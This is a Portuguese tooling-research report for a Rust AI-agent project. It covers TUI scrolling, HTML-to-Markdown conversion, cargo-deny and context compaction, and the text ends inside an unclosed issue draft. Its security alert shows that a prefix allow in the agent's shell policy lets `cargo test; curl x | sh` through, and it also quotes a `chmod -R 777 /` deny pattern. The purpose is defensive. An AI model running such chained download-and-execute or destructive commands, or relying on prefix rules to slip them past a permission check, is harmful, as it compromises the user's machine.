# Pesquisa de ferramentas e metodologias — 2026-12-10

- **Foco:** Libs, TUI, skills, metodologias, features
- **Resumo executivo:** Primeiro, corrigir o allow por prefixo do shell em `kai-policy`: uma decisão lembrada para `cargo test` também libera `cargo test; <qualquer comando>` (ver [Alerta de segurança](#alerta-de-segurança-fora-da-lista-de-itens)).
  Depois, o item 1: o chat da TUI recorta linhas antes da quebra e tende a esconder o fim de respostas longas (ganho alto, esforço baixo).
  Em seguida, `htmd` no `http.get` e `cargo-deny` no CI, que já tem um achado concreto (SQLite embutido com advisory).
- **Método:** diagnóstico do código, busca na web, triagem e análise item a item; corte em 2026-11-09 para libs e 2026-06-10 para metodologias. Os ganhos não foram medidos por execução: "verificado-no-codigo" significa que o mecanismo foi conferido por leitura, não que o ganho foi medido.

## Tabela-resumo

| Item | Tipo | Área (caminho) | Ganho | Esforço | Veredito |
|---|---|---|---|---|---|
| 1. Rolagem do chat com `Paragraph::line_count` | recurso | `crates/kai-tui/src/lib.rs` | alto | baixo | Incorporar, com teste de regressão |
| 2. htmd | lib | `crates/kai-tools/src/lib.rs` | médio | baixo | Incorporar só para `text/html`, com guarda de profundidade e medição |
| 3. cargo-deny | recurso | `.github/workflows/ci.yml` + `deny.toml` | médio | baixo | Incorporar no CI |
| 4. CliffCompaction (recorte) | metodologia | `crates/kai-core`, `crates/kai-providers` | médio | médio | Duas etapas; mascaramento desligado por padrão |
| 5. insta | lib (dev) | `crates/kai-tui`, `crates/kai-daemon/tests` | baixo | baixo | Escopo mínimo, junto do item 1 |
| 6. Especificação Agent Skills | metodologia | `crates/kai-memory`, `crates/kai-daemon` | médio | médio | Incorporar em duas fases |

## Onde o projeto pode ganhar

| Lacuna | Caminho | Itens que a atendem |
|---|---|---|
| Contagem de tokens e compactação ignoram resultados de ferramentas | `crates/kai-core`, `crates/kai-providers`, `crates/kai-daemon/src/run.rs` | 4 (parcial: contagem e mascaramento no loop; o resumo entre turnos não muda) |
| Sem avaliação de qualidade do agente, de prompts e skills | `crates/kai-daemon/tests/token_audit.rs`, `crates/kai-providers/src/mock.rs` | 5 (parcial: só detecta mudança de texto; não é eval) |
| Chat da TUI corta texto e renderiza Markdown mínimo | `crates/kai-tui/src/lib.rs` | 1 (corte e rolagem), 5 (regressão de layout). Markdown: nenhum nesta execução |
| Composer é só uma String e não há comandos locais | `crates/kai-tui/src/lib.rs` | nenhum nesta execução |
| Prefixo fixo sem cache de prompt nem schemas sob demanda | `crates/kai-providers/src/anthropic.rs`, `crates/kai-tools/src/lib.rs` | nenhum nesta execução |
| Skills fora do padrão, sem confiança e com falhas silenciosas | `crates/kai-memory`, `crates/kai-daemon/src/compose.rs` | 6 (layout e diagnóstico; confiança fica de fora) |
| Shell: bloqueio por substring, netos sobrevivem ao timeout, `truncate` pode entrar em pânico | `crates/kai-policy`, `crates/kai-tools` | nenhum nesta execução (ver o alerta abaixo) |
| `http.get` aprova só o domínio inicial e devolve a página crua | `crates/kai-tools`, `crates/kai-policy` | 2 (parcial: página crua e truncamento; SSRF e redirect ficam abertos) |
| Cliente MCP confunde requisição do servidor com resposta | `crates/kai-mcp/src/lib.rs` | nenhum nesta execução |
| CI sem auditoria, fuzz, testes de propriedade ou snapshot | `.github/workflows/ci.yml` | 3 (auditoria), 5 (snapshot). Fuzz e propriedade: nenhum nesta execução |

## Alerta de segurança (fora da lista de itens)

Surgiu na análise do `brush-parser` (descartado) e foi reconferido por leitura na redação deste relatório. Nada foi executado.

- `remember_match` (`crates/kai-policy/src/lib.rs:592-608`) usa `target.starts_with(pattern)` para shell, e `rule_matches` (linhas 535-539) faz o mesmo com a regra `starts_with`.
- Com `cargo test` lembrado como permitido, `cargo test; curl x | sh` recebe **Allow**, inclusive no perfil `job`, porque as decisões lembradas vêm antes dos padrões de classe (linhas 474-482). A lista de negações (`destructive_shell`) não cobre esse exemplo.
- Na mesma função, o padrão `chmod -R 777 /` (linha 411) nunca casa: o comando é convertido para minúsculas e o padrão tem `R` maiúsculo.

A análise citava uma issue para essa correção, mas o texto dela não chegou ao consolidado. A proposta abaixo foi escrita na redação do relatório:

```markdown
Título: Impedir que allow por prefixo de shell cubra comandos encadeados

## Contexto
Em `crates/kai-policy/src/lib.rs`, decisões lembradas (`remember_match`) e regras `starts_with`
(`rule_matches`) comparam só o prefixo do comando. Com `cargo test` permitido,
`cargo test; curl x | sh` é Allow, inclusive no perfil job. Diagnóstico por leitura.

## Proposição
- Para a classe Shell, um allow por prefixo só vale se o comando não tiver operadores de
  encadeamento, redirecionamento ou substituição (`;`, `&`, `|`, `<`, `>`, crase, `$(`, quebra de linha).
  Caso contrário, segue para o padrão da classe (Ask; Deny no perfil job). Sem dependência nova.
- Exigir fronteira de palavra depois do prefixo.
- Regras de deny continuam valendo como hoje.
- Corrigir o padrão `chmod -R 777 /`, que nunca casa.

## Critérios de aceitação
- [ ] Teste que reproduz o caso falha antes e passa depois, nos perfis interactive e job.
- [ ] `cargo test --all` continua coberto por `cargo test` lembrado.
- [ ] `cargo testx` não é coberto.
- [ ] `chmod -R 777 /` é negado.
- [ ] Revisão do `security-reviewer`.
```

---

## Itens

### 1. Rolagem do chat por linhas já quebradas com `Paragraph::line_count` (ratatui 0.30) — RECURSO

#### O que é
API do ratatui que informa quantas linhas físicas um `Paragraph` com wrap ocupa numa dada largura.

- **URL:** https://github.com/ratatui/ratatui
- **Licença:** MIT
- **Atividade:** último commit em main em 2026-12-08T20:11:52Z (feed de commits, conferido na triagem).

#### Compatibilidade
- Conferido nas fontes locais do registry e no `Cargo.lock`: ratatui 0.30.2 e ratatui-widgets 0.3.2 já estão resolvidos; MSRV 1.88.0, já exigida hoje (toolchain local 1.100.1).
- A feature `unstable-rendered-line-info = []` não puxa dependência nova (`instability` já está no lock), não tem build C/C++ nem runtime async e não toca Slint.
- Ligar uma feature vazia não deve alterar o `Cargo.lock`, então `--locked` deve passar (nenhum build foi rodado).
- **Ressalva:** `line_count` é marcada com `#[instability::unstable]`. A issue de rastreio #293 virou a discussão #1925 em 2025-06-24, sem estabilização vista. Um upgrade do ratatui pode exigir ajuste.

#### Onde se encaixa
**Área:** TUI: rolagem e recorte do transcript — `crates/kai-tui/src/lib.rs`

**Hoje (lido no código):** `draw_chat` (linhas 1071-1169) monta `lines` com todas as mensagens e o stream. Nas linhas 1156-1159 faz `skip_back = height-1 + app.scroll` e `skip(start).take(height)` sobre linhas **lógicas**; só depois aplica `Wrap { trim: false }` (1165-1167). Com qualquer linha quebrada, o excedente é cortado embaixo, justamente o fim da resposta e o cursor de streaming. Se um único parágrafo ocupa mais linhas físicas que a área, o final fica inalcançável. `app.scroll` (268, 748-767) também não tem teto.

**Proposta:**
- Com largura interna `rect.width - 2`, percorrer `lines` de trás para frente somando `Paragraph::new(line.clone()).wrap(Wrap{trim:false}).line_count(w)`, sem `Block` (com bloco, `line_count` soma as bordas: `paragraph.rs` 0.3.2, linhas 337-366).
- Parar ao atingir `height + scroll` e renderizar a fatia com `.scroll((resto, 0))`.
- Se as linhas acabarem antes, limitar `app.scroll` a `total - height` (saturando em 0); `draw_chat` já recebe `&mut App`.
- Habilitar a feature em `crates/kai-tui/Cargo.toml` ou no `[workspace.dependencies]` (`Cargo.toml:22`).

Cada linha lógica quebra de forma independente, então a soma por linha é exata. O custo do wrap fica em O(altura + rolagem), e o cache por mensagem é desnecessário na primeira versão. Nenhum invariante é afetado: só o cliente fino muda. `app.scroll` passa a significar linhas físicas; o teste da linha 1909 deve continuar válido (não executado).

#### Ganhos possíveis

| Ganho | Magnitude | Origem | Como medir |
|---|---|---|---|
| Fim de respostas longas e cursor de streaming voltam a aparecer | alto | verificado-no-codigo | `TestBackend` 50x20 (helper `render`, linha 1698), linhas de mais de 200 colunas terminando em `FIM`; o buffer deve conter `FIM`. Falha antes, passa depois (defeito deduzido por leitura) |
| Rolagem anda por linha visível e alcança qualquer trecho | médio | verificado-no-codigo | Parágrafo de palavras numeradas maior que a área: início, meio e fim aparecem; cada passo desloca uma linha física |
| `scroll` deixa de acumular além do topo | baixo | verificado-no-codigo | `scroll = 10_000`, renderizar, esperar `scroll == total - altura`; um decremento muda o buffer |
| Custo extra por frame limitado à altura mais a rolagem | baixo | estimativa | Cronometrar `terminal.draw` com 2.000 mensagens, antes e depois. A montagem de `lines` e `parse_inline` (1089-1119) já é O(histórico) e não muda |

#### Avaliação crítica
- **Fortes:** corrige um defeito visível na função principal da TUI, em uma função só, sem crate nova. Usa o mesmo `WordWrapper` da renderização, então contagem e desenho não divergem.
- **Fracos:** depende de API instável; cria um `Paragraph` temporário por linha a cada frame de 50 ms durante animação.
- **Riscos:** `Paragraph::scroll` usa u16 (só importa se uma linha lógica passar de 65 mil linhas físicas). Confirmar por teste que linha vazia conta como 1 e tratar largura interna 0. Rolagem grande volta a custar O(rolagem).
- **Alternativa descartada:** quebrar as linhas no cliente duplica o algoritmo do ratatui e pode divergir.
- **Fora:** Markdown em blocos, cache por mensagem, âncora de posição quando chega texto novo, zerar a rolagem ao enviar ou trocar de sessão.

#### Veredito
Incorporar no `kai-tui`: ligar `unstable-rendered-line-info`, calcular a janela por linhas físicas a partir do fim, limitar `app.scroll` e cobrir com teste de regressão. Sem cache até a medição pedir.

#### Issue proposta

```markdown
Título: Corrigir o corte e a rolagem do chat da TUI contando linhas já quebradas

## Contexto
`draw_chat` (crates/kai-tui/src/lib.rs:1156-1167) escolhe a janela visível com `skip/take` sobre linhas lógicas e só depois aplica `Paragraph::wrap`. Com linhas longas, o fim da resposta e o cursor de streaming ficam fora da tela; um parágrafo maior que a área tem o final inalcançável. `app.scroll` também conta linhas lógicas e não tem limite superior. Diagnóstico por leitura do código: o primeiro passo é o teste que reproduz.

## Proposição e onde
- Ligar a feature `unstable-rendered-line-info` do ratatui 0.30 (crates/kai-tui/Cargo.toml ou `[workspace.dependencies]`).
- Em `draw_chat`, percorrer as linhas de trás para frente somando `Paragraph::line_count(largura - 2)` por linha (sem `Block`) até `altura + scroll`.
- Renderizar a fatia com `.scroll((resto, 0))`.
- Limitar `app.scroll` a `total_fisico - altura` quando se chega ao topo.
- Sem cache por mensagem nesta etapa.

## Área afetada
Somente `crates/kai-tui`. Sem mudança de protocolo, daemon, core ou GUI. Sem crate nova.

## Ligação com SPEC/ADR
SPEC §5.2 (TUI: conversa em streaming) e FR-G1 (TUI responsiva por colunas). Respeita o invariante de cliente fino. Não exige ADR; registrar em comentário que a API é instável (ratatui #293, discussão #1925) e deve ser revista em upgrades.

## Ganho esperado e como medir
- Fim da resposta sempre visível com a rolagem em zero: teste com TestBackend.
- Rolagem por linha física: teste com parágrafo maior que a área.
- Custo por frame (estimativa de que é desprezível): cronometrar `terminal.draw` com 2.000 mensagens antes e depois.

## Critérios de aceitação
- [ ] Teste de regressão (50x20, linhas de mais de 200 colunas terminando em marcador) falha antes e passa depois.
- [ ] Durante o streaming de um parágrafo longo, o cursor `▌` aparece na tela.
- [ ] Cada passo de rolagem desloca uma linha física e o topo do histórico é alcançável.
- [ ] `app.scroll` é limitado após o desenho; um passo para baixo no topo já move a tela.
- [ ] Linha vazia, largura interna 0 e terminal 2x4 não causam pânico nem erro de contagem.
- [ ] Testes atuais do kai-tui passam; clippy sem avisos; Cargo.lock não é editado à mão.
```

---

### 2. htmd — LIB

#### O que é
Conversor de HTML para Markdown com tabelas, blocos de código e `skip_tags`.

- **URL:** https://github.com/letmutex/htmd
- **Licença:** Apache-2.0
- **Atividade:** 0.7.0 publicado em 2026-11-29; último commit em main em 2026-12-04 (feed atom; a API REST respondeu 403).

#### Compatibilidade
- Apache-2.0, compatível com o MIT; html5ever, markup5ever e web_atoms são MIT OR Apache-2.0.
- Dependências diretas: html5ever 0.40 e ego-tree 0.11 (feature padrão). Transitivas: markup5ever, tendril, web_atoms, string_cache e codegen em build.rs, phf, log, memchr. Estimativa de 8 a 10 crates novos (`cargo tree` não foi rodado).
- Sem C/C++ e sem runtime async; API síncrona. Não toca Slint.
- MSRV: edition 2024; web_atoms declara 1.85 e o uso de let-chains exige na prática Rust 1.88 ou mais novo (dedução). A máquina tem 1.100.1.
- Maturidade: autor único, API 0.x com mudanças em 0.6.0, 2 issues abertas.

#### Onde se encaixa
**Área:** ferramentas embutidas (`http.get`) — `crates/kai-tools/src/lib.rs`

**Hoje (lido no código):** `http_get` (linhas 687-704) não olha o Content-Type, faz `take(64 KiB).read_to_string` e devolve o corpo cru, sem marca de truncamento. Se o corte partir um caractere multibyte, ou a página não for UTF-8, a ferramenta falha (dedução; não executado). Depois, o Headroom nativo (`run.rs`, `compress_output`; `kai-tokens/src/headroom.rs:72-130`) não trata HTML:
- com 40 linhas ou mais, vira cabeça e cauda de cerca de 125 linhas: `<head>` e scripts ficam e o miolo some;
- com "error", "timeout" ou "failed" no texto (comum em JS), mantém até 200 linhas por outro caminho;
- minificado com menos de 40 linhas passa inteiro (até cerca de 16 mil tokens estimados).

**Proposta (aditiva):**
1. Ler `resp.content_type()`.
2. Para `text/html` e `application/xhtml+xml`: baixar com teto próprio maior (ex.: 1 MiB), decodificar com `from_utf8_lossy`, converter em módulo novo `html.rs` e só então truncar em 64 KiB, em fronteira de caractere, com marca `[truncado]`.
3. Pular `script`, `style`, `noscript`, `svg`, `iframe` e `template`, preservando o título.
4. Outros tipos seguem como texto; falha de conversão devolve o texto cru truncado.
5. Ajustar a descrição do ToolSpec.

Não toca `kai-core`, protocolo, política nem Slint. SSRF, redirect e extração de domínio não mudam. `headroom.retrieve` passa a devolver o Markdown. O `@url` do roadmap P1 pode reusar o módulo.

#### Ganhos possíveis

| Ganho | Magnitude | Origem | Como medir |
|---|---|---|---|
| O recorte que chega ao modelo contém o conteúdo, não `<head>` e scripts | médio | estimativa | Fixtures HTML reais com frase-sentinela no meio; ver se sobrevive a `http_get` + `compress_native`, antes e depois (o mecanismo do corte foi verificado; a frequência, não) |
| Menos tokens por `http.get` em HTML, sobretudo minificado; pode ser nulo em páginas já recortadas | médio | estimativa | `estimate_tokens` após `compress_native`, com e sem conversão; opcionalmente o usage real em 3 URLs |
| Conteúdo depois dos primeiros 64 KiB de marcação fica alcançável | médio | estimativa | `TcpListener` local com 100 KiB de script/style antes do texto; a sentinela deve aparecer |
| CPU desprezível frente à rede (cerca de 16 ms para 1,37 MB em Apple M4) | baixo | fonte-externa (README do htmd) | Cronometrar a maior fixture em release; número não validado nesta máquina |

#### Avaliação crítica
- **Fortes:** encaixe localizado, Rust puro síncrono, parser do Servo, tabelas e código preservados. Complementa o ADR-0015.
- **Fracos:** não é extrator de conteúdo (nav, rodapé e links longos continuam); páginas renderizadas por JS seguem vazias; 8 a 10 crates para uma ferramenta.
- **Risco principal:** o percurso do htmd é recursivo e não foi visto limite de profundidade (`src/dom_walker.rs`). HTML hostil com milhares de níveis pode estourar a pilha da thread do run e abortar o daemon inteiro (dedução, não testada). Aumentar o teto de download piora. Exige guarda iterativa de profundidade (há `html_to_tree`) e teste de regressão antes de ligar.
- **Outros riscos:** o Headroom ainda recorta o Markdown por linhas (ganho parcial); injeção de prompt por texto oculto continua; charset não UTF-8 fica com caracteres substituídos.
- **Fora:** SSRF, redirect, filtro de IP, política por domínio (issue própria, mais prioritária por ser segurança), readability, busca web.
- **Independe do htmd:** marca de truncamento e corte seguro em UTF-8. Em `run.rs:825`, `clipped.truncate(4000)` entra em pânico se o byte 4000 cair no meio de um caractere. A linha 533 (`truncate(8000)`) tem o mesmo padrão (visto na redação do relatório); vale corrigir as duas.

#### Veredito
Incorporar em `crates/kai-tools`, só para `text/html`, com guarda de profundidade e medição em corpus junto do Headroom. Corrigir leitura e truncamento UTF-8 mesmo sem a dependência. Tratar SSRF e redirect em issue separada.

#### Issue proposta

```markdown
Título: Converter HTML em Markdown no http.get e truncar com segurança depois da conversão

## Contexto
`http_get` (crates/kai-tools/src/lib.rs:687-704) devolve o corpo cru, limitado a 64 KiB, sem marca de truncamento. `take` seguido de `read_to_string` pode falhar quando o corte parte um caractere UTF-8. Em seguida, o Headroom nativo (crates/kai-tokens/src/headroom.rs, via `compress_output` em crates/kai-daemon/src/run.rs) recorta HTML por linhas, em cabeça e cauda, o que tende a manter `<head>` e scripts e a perder o conteúdo. HTML minificado passa inteiro.

## Proposição e onde
1. Ler o corpo com teto de bytes próprio, decodificar com perda tolerada e truncar em fronteira de caractere, com marca `[truncado]`. Este passo não precisa de dependência nova.
2. Adicionar `htmd` (Apache-2.0) em `[workspace.dependencies]` e usá-lo em um módulo novo de kai-tools, apenas para `text/html` e `application/xhtml+xml`.
3. Pular `script`, `style`, `noscript`, `svg`, `iframe` e `template`, preservando o título.
4. Limitar a profundidade da árvore por percurso iterativo antes de converter (o htmd percorre recursivamente). Acima do limite, ou em caso de erro, devolver o texto cru truncado.
5. Atualizar a descrição do ToolSpec `http.get`.
6. Corrigir `clipped.truncate(4000)` (e `truncate(8000)`) em run.rs para cortar em fronteira de caractere.

## Área afetada
crates/kai-tools (principal); crates/kai-daemon/src/run.rs (só o item 6); Cargo.toml raiz.

## Ligação com SPEC/ADR
SPEC FR-T1 (busca HTTP como ferramenta nativa); ADR-0015 (compressão de resultados, que hoje não trata HTML); roadmap P1 `@url` pode reusar o conversor.

## Fora de escopo
SSRF, redirects, filtro de IP e política por domínio (issue separada); extração do tipo readability; páginas renderizadas por JS.

## Ganho esperado e como medir
Estimativa, ainda não medida: mais conteúdo útil dentro do recorte e menos tokens, sobretudo em páginas minificadas. Medir com um corpus de fixtures HTML, comparando `estimate_tokens` e a presença de frases-sentinela depois de `compress_native`, antes e depois. Se o corpus não mostrar melhora, não incorporar a dependência.

## Critérios de aceitação
- [ ] Corpo maior que o teto, com caractere multibyte na fronteira, não gera erro nem pânico e traz a marca de truncamento.
- [ ] Resposta `text/html` vira Markdown sem conteúdo de script e style.
- [ ] JSON e texto puro saem sem conversão.
- [ ] Texto que vem depois de 64 KiB de marcação aparece na saída.
- [ ] HTML com 100 mil níveis de aninhamento não derruba o processo (teste de regressão).
- [ ] `clipped.truncate` não entra em pânico com texto acentuado.
- [ ] Testes offline com servidor local, sem rede externa.
- [ ] Medição antes e depois registrada no PR.
- [ ] Pipeline do CI passa (fmt, clippy, test, build com --locked).
```

---

### 3. cargo-deny — RECURSO

#### O que é
Auditoria de advisories, licenças, bans e fontes das dependências Cargo.

- **URL:** https://github.com/EmbarkStudios/cargo-deny
- **Licença:** MIT OR Apache-2.0
- **Atividade:** 0.22.3 em 2026-12-03 (página de releases); `pushed_at` 2026-12-08 (dados da coleta; a API respondeu 403 na análise).

#### Compatibilidade
- Binário só de CI: zero dependência no produto, sem async e sem C/C++ no build do kAI; não afeta PKGBUILD nem FR-B1/FR-B2.
- O crate declara rust-version 1.95.0, o que só importa para quem compilar a ferramenta.
- A imagem da action traz Rust 1.85 por padrão: passar `rust-version: stable`. Não foi verificado qual versão a tag `@v2` embute.
- `advisories` precisa de rede para baixar o advisory-db.
- Não foi instalado nem executado: o resultado esperado vem de cruzamento manual do lock e do `cargo metadata` com o RustSec.

#### Onde se encaixa
**Área:** CI e cadeia de suprimentos — `.github/workflows/ci.yml` (job novo) + `deny.toml` (novo, na raiz)

**Hoje:** `ci.yml` tem um único job `check` (fmt, clippy, test, build); `release.yml` só roda test e build; não há `deny.toml`; `ROADMAP.md:71` (Fase 8) pede a revisão.

**Proposta:** job `deny` separado, sem bibliotecas do Slint/Skia e sem compilar:
1. `licenses bans sources` bloqueando o PR;
2. `advisories` em job próprio, não bloqueante no PR e bloqueante num `schedule` novo.

`deny.toml` montado do grafo real (`cargo metadata --locked --offline`, Linux x86_64, 566 pacotes):
- permitir MIT, Apache-2.0, Apache-2.0 WITH LLVM-exception, BSD-2-Clause, BSD-3-Clause, ISC, Zlib, Unicode-3.0, Unicode-DFS-2016, CDLA-Permissive-2.0 e WTFPL;
- exceção por crate para os 13 pacotes Slint, com `LicenseRef-Slint-Royalty-free-2.0` (opção do ADR-0016);
- `multiple-versions = "warn"` (28 nomes com mais de uma versão);
- sources: só crates.io.

Não muda crate, `Cargo.lock`, protocolo nem runtime.

#### Ganhos possíveis

| Ganho | Magnitude | Origem | Como medir |
|---|---|---|---|
| Achado real: `libsqlite3-sys` 0.30.1 (rusqlite 0.32, `bundled`) afetado por RUSTSEC-2026-0459 (CVE-2026-119375, CVSS 6.8; corrigido em >=0.39.0 via rusqlite 0.41, Rust 1.89). Exposição aparente baixa: exige db/-wal escrito por terceiro | médio | verificado-no-codigo (versão no lock; advisory vem do RustSec) | `cargo deny check advisories` lista o ID antes da atualização e passa depois (ou com ignore justificado) |
| Aviso de dependência direta sem manutenção: `chrono` 0.4.45 (RUSTSEC-2026-0543) | baixo | estimativa | Conferir na primeira execução quais avisos de unmaintained saem |
| Advisory novo em dependência exposta a entrada externa passa a ser visto (há registros recentes para serde_json, rustls, tokio, url, pulldown-cmark; o lock atual já está corrigido) | médio | fonte-externa | Job agendado: tempo entre a emissão do advisory e o PR que atualiza o lock |
| Trava de licença e origem; fixa o uso do Slint sob Royalty-free 2.0 | médio | verificado-no-codigo | Retirar temporariamente a exceção de um crate Slint e confirmar que `check licenses` falha |
| Cumpre a revisão de dependências da Fase 8 | baixo | verificado-no-codigo | Job verde e item marcado no ROADMAP |

#### Avaliação crítica
- **Fortes:** um arquivo e um job, fora do produto, com retorno concreto.
- **Fracos:** manter allowlist e exceções do Slint por nome e justificar cada ignore; `bans` rende pouco além de avisos.
- **Riscos:** ignores permanentes viram ruído (usar `ignore-expiry`); job agendado só serve se alguém olhar a falha.
- **Alternativa:** `cargo-audit` cobre só advisories.
- **Fora:** auditoria de SQLite/Skia do sistema, código das dependências, SBOM, fuzz. Atualizar rusqlite e trocar chrono são issues separadas. O cruzamento com o RustSec foi por título do advisory e pode não ser exaustivo.
- **Nota operacional:** o `/tmp` (tmpfs de 7,8 GB) estava 100% cheio durante a análise e atrapalhou comandos.

#### Veredito
Incorporar no CI: `deny.toml` montado do grafo real, `licenses/bans/sources` bloqueando o PR e `advisories` agendado. Abrir em paralelo a triagem de RUSTSEC-2026-0459.

#### Issue proposta

```markdown
Título: Adicionar cargo-deny ao CI para auditar advisories, licenças e fontes das dependências

## Contexto
`.github/workflows/ci.yml` roda fmt, clippy, test e build, sem auditoria de dependências, e não há `deny.toml`. O ROADMAP (Fase 8) pede `cargo audit`/revisão de dependências.

Cruzando o `Cargo.lock` com o RustSec em 10/12/2026 (sem executar o cargo-deny):
- `libsqlite3-sys 0.30.1` (rusqlite 0.32, `bundled`) é afetado por RUSTSEC-2026-0459 / CVE-2026-119375. Correção: libsqlite3-sys >=0.39.0 (rusqlite 0.41, Rust 1.89). Exposição aparente baixa: exige um db/-wal escrito por terceiro.
- `chrono` (dependência direta) está marcado como sem manutenção: RUSTSEC-2026-0543.

## Proposição e onde
- Novo `deny.toml` na raiz:
  - `[graph] targets = ["x86_64-unknown-linux-gnu"]`.
  - Licenças permitidas: MIT, Apache-2.0, Apache-2.0 WITH LLVM-exception, BSD-2-Clause, BSD-3-Clause, ISC, Zlib, Unicode-3.0, Unicode-DFS-2016, CDLA-Permissive-2.0, WTFPL.
  - Exceções por crate, com `LicenseRef-Slint-Royalty-free-2.0`: slint, slint-build, slint-macros, i-slint-backend-linuxkms, i-slint-backend-selector, i-slint-backend-testing, i-slint-backend-winit, i-slint-common, i-slint-compiler, i-slint-core, i-slint-core-macros, i-slint-renderer-skia, i-slint-renderer-software.
  - `bans.multiple-versions = "warn"`; sources somente crates.io.
- Em `.github/workflows/ci.yml`, job novo com `EmbarkStudios/cargo-deny-action@v2` (`rust-version: stable`):
  - `check licenses bans sources` bloqueante;
  - `check advisories` não bloqueante no PR e bloqueante em um `schedule` novo.

## Área afetada
CI e arquivo de configuração na raiz. Nenhum crate, protocolo ou binário muda.

## SPEC/ADR
- ROADMAP Fase 8 (revisão de dependências).
- ADR-0016 (Slint sob Royalty-free 2.0).
- FR-B1/FR-B2 não são afetados (ferramenta só de CI).

## Ganho esperado e como medir
- Advisories passam a aparecer no CI: a primeira execução deve apontar RUSTSEC-2026-0459 (estimativa até rodar).
- Licença ou fonte fora da política falha o PR: validar removendo temporariamente uma exceção do Slint.

## Critérios de aceitação
- [ ] `deny.toml` versionado, com `check licenses bans sources` passando no estado atual.
- [ ] Job no CI, separado do `check`, sem instalar bibliotecas de sistema nem compilar o workspace.
- [ ] Advisories em execução agendada; falha de advisory não bloqueia PR sem relação.
- [ ] Todo `ignore` e toda exceção têm justificativa; ignores de advisory têm expiração.
- [ ] RUSTSEC-2026-0459 e RUSTSEC-2026-0543 triados (issue de atualização ou ignore justificado).
- [ ] Teste negativo de licença conferido uma vez e registrado no PR.
```

---

### 4. CliffCompaction: compactação que só trunca ou descarta (com o contra-estudo) — METODOLOGIA

#### O que é
Autocompactação que nunca reescreve: descarta resultados longos de ferramenta, mantém a assinatura da chamada e os turnos recentes e nunca compacta uma compactação.

- **URL:** https://arxiv.org/abs/2609.26779
- **Licença:** não se aplica (técnica). Artigo em CC-BY-4.0; código de referência (Python, https://github.com/nguyenvuthientrang/cliffcompaction) com licença MIT na página.
- **Atividade:** arXiv 2609.26779 v1 de 2026-09-22; contra-estudo arXiv 2610.31778 v2 revisado em 2026-11-20 (ambos conferidos). Data do último commit do repositório não conferida.

#### Compatibilidade
Sem dependência nova, build C/C++, async ou mudança de MSRV, protocolo ou Slint. Pré-requisitos para o kAI:
- A premissa de que o descartado se recupera refazendo a chamada é fraca aqui: shell, http e MCP podem ter efeito colateral ou saída diferente, e repetir conta para `max_repeats=3`, que encerra a Run.
- O CCR (`headroom.retrieve`) só guarda o original quando o Headroom comprimiu.
- Não há harness de eval (roadmap P0): a opção deve nascer desligada.

#### Onde se encaixa
**Área:** loop do agente, contexto e contagem de tokens — `crates/kai-core/src/lib.rs`; `crates/kai-providers/src/lib.rs`

Recomendado só um recorte: **mascarar resultados antigos e longos de ferramenta dentro do loop**.

**Hoje (lido no código):**
- A única compactação roda antes da 1ª chamada (`kai-core` 149-177).
- Nesse ponto não há `ToolResult`: o histórico entre turnos é só texto de user/assistant (`run.rs` 103-111) e o subagente começa vazio. A regra do artigo aplicada ali não mudaria nada.
- No loop (209 em diante), cada passo reenvia `messages.clone()` com todos os resultados, sem teto de contexto além do orçamento acumulado.
- `estimate_request` (`kai-providers` 1063) não conta `ToolResult`, o que subestima o input quando o provedor não informa usage.

**Proposta:**
1. `estimate_request` soma o conteúdo de `Block::ToolResult`.
2. Acima de um limiar, uma função pura em `kai-core` troca, na cópia enviada ao provedor, os resultados com mais de N chars (500 no artigo), fora dos K passos recentes, por um marcador com o tamanho original. Pares call/result e `tool_call_id` ficam intactos.

**Não adotar:** proxy HTTP, troca do `summarize` entre turnos, corte de argumentos de ToolCall ou de Thinking na primeira versão.

**Invariantes:** `kai-core` sem I/O (mantido); FR-M5; o GLOSSARY pede evitar "truncamento" como Compactação, então nomear e registrar em ADR. System, Política, skills e prompt do usuário não são tocados.

**Fora deste escopo, visto na leitura:** uma sessão que passa do limiar volta a ser resumida inteira a cada turno, porque `run.rs` recarrega todos os turnos. Vale issue separada.

#### Ganhos possíveis

| Ganho | Magnitude | Origem | Como medir |
|---|---|---|---|
| Estimativa inclui resultados: corrige o input contabilizado sem usage (FR-M6) e no mock | médio | verificado-no-codigo | `ChatRequest` com `ToolResult` de 40.000 chars deve estimar cerca de 10.000 tokens a mais |
| Menos tokens reenviados e menos Runs abortadas pelo orçamento de 200k (um resultado de 64 KiB não comprimido, reenviado em 15 passos, custa cerca de 240k tokens pela aritmética) | médio | estimativa | Provedor Scripted com saídas grandes por 10 passos, com e sem a opção; depois 3 a 5 tarefas reais comparando `tokens_in` |
| Custo no artigo: até cerca de 50% menor (Terminal-Bench 2.0, Kimi K2.6: US$0,40 → US$0,19 com 16K). No SWE-bench Verified, bem menor (US$0,19 → US$0,17); com 8K o sucesso caiu de 73,9% para 67,6% | baixo | fonte-externa | Não extrapolar para o kAI (Run limitada a 16 passos); medir tokens, passos e sucesso nas tarefas próprias |
| Menor risco de estourar a janela no meio de uma Run, sem chamada extra de LLM | médio | estimativa | Limiar baixo: request estimado fica limitado entre passos; modelo local de janela 8k lendo vários arquivos |

#### Avaliação crítica
- **Fortes:** regra determinística, barata, testável com os fakes de `kai-core`; complementa o Headroom; só age acima do limiar.
- **Fracos:** quase todo o artigo não se aplica ao kAI de hoje; é preprint v1 com resultados dos próprios autores.
- **Contra-estudo:** com OpenCode, 3 modelos de fronteira e 3 benchmarks longos, não achou método melhor que a auto-sumarização padrão, viu perdas de até 20 pontos em alguns modelos ao descartar mais, e mostra que restrições e instruções de trabalho somem na compactação.
- **Riscos:** o modelo repetir chamadas (gastando passos, disparando o detector de laço ou repetindo efeito colateral); mascarar saída ainda necessária; invalidar o cache de prefixo a cada corte (cortar em degraus).
- **Fora:** tokenizador real, calibração pelo usage, proxy, persistir resultados entre turnos, compactação manual de FR-M5.

#### Veredito
Incorporar em duas etapas: corrigir já `estimate_request`; depois o mascaramento em `kai-core`, desligado por padrão, com ADR curto, ligado só após medir em tarefas de verificação. Não substituir o resumo entre turnos nem prometer os números do artigo.

#### Issue proposta

```markdown
Título: Contar resultados de ferramentas na estimativa e mascarar os antigos dentro do loop do agente

## Contexto
- `estimate_request` (crates/kai-providers/src/lib.rs:1063) não conta `Block::ToolResult`.
- A compactação só é avaliada antes da 1ª chamada (crates/kai-core/src/lib.rs:149-177), quando o histórico ainda não tem resultados de ferramenta.
- Dentro do loop (kai-core:209 em diante), todos os resultados são reenviados a cada passo, sem teto além do orçamento acumulado.

Referências: CliffCompaction (arXiv:2609.26779, 2026-09-22) e o contra-estudo "Benchmarks Are Surprisingly Compaction-Friendly" (arXiv:2610.31778 v2, 2026-11-20), que alerta para perda de qualidade e de restrições ao compactar.
